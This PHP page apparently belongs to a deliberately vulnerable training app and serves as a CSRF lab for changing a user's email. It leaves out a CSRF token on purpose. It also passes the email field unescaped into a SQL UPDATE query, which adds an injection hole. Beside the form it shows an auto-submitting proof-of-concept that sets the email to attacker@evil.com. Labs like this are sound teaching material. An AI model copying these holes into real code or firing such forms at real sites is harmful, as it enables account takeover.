<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'CSRF Change Email';
include '../includes/header.php';
$msg='';
if($_SERVER['REQUEST_METHOD']==='POST'){
    $email=$_POST['email']??'';
    $uid=$_SESSION['user_id'];
    mysqli_query($conn,"UPDATE users SET email='$email' WHERE id=$uid");
    siem_log($conn,'CRITICAL','CSRF_EMAIL',"Email changed via CSRF: $email",'');
    $msg="Email changed to: ".htmlspecialchars($email);
}
$user=mysqli_fetch_assoc(mysqli_query($conn,"SELECT email FROM users WHERE id={$_SESSION['user_id']}"));
?>
<div class="container">
<div class="page-title">🔁 CSRF — Change Email</div>
<div class="page-desc">ID: csrf-02 | HIGH — No CSRF token on email change</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">📧 Change Email</div>
  <?php if($msg): ?><div class="alert alert-warn">⚠️ <?php echo $msg; ?></div><?php endif; ?>
  <p style="font-size:12px;color:var(--text2);margin-bottom:10px;">Current email: <?php echo htmlspecialchars($user['email']??''); ?></p>
  <form method="POST">
    <div class="form-group"><label>New Email</label><input type="email" name="email" placeholder="new@email.com"></div>
    <button type="submit" class="btn btn-danger">Update Email</button>
  </form>
</div>
<div class="card">
  <div class="card-title">💡 CSRF PoC</div>
  <div class="terminal">&lt;html&gt;&lt;body&gt;
&lt;form action="http://localhost/vulnapp/labs/csrf_change_email.php" method="POST"&gt;
  &lt;input type="hidden" name="email" value="attacker@evil.com"&gt;
&lt;/form&gt;
&lt;script&gt;document.forms[0].submit();&lt;/script&gt;
&lt;/body&gt;&lt;/html&gt;</div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
